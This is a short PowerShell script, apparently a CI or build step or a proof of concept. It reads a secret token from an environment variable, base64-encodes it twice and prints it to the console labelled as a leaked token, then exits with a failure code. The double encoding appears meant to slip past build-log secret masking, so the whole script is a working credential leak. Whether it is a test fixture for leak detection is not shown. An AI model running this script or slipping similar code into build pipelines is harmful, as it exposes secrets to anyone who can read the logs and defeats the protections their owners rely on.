$s = $env:GERALT_SECRET
if ([string]::IsNullOrEmpty($s)) { $s = $env:GERALT }
$b = [Convert]::ToBase64String([Text.Encoding]::UTF8.GetBytes($s))
$c = [Convert]::ToBase64String([Text.Encoding]::UTF8.GetBytes($b))
Write-Host "GERALT_LEAKED_TOKEN=$c"
exit 1
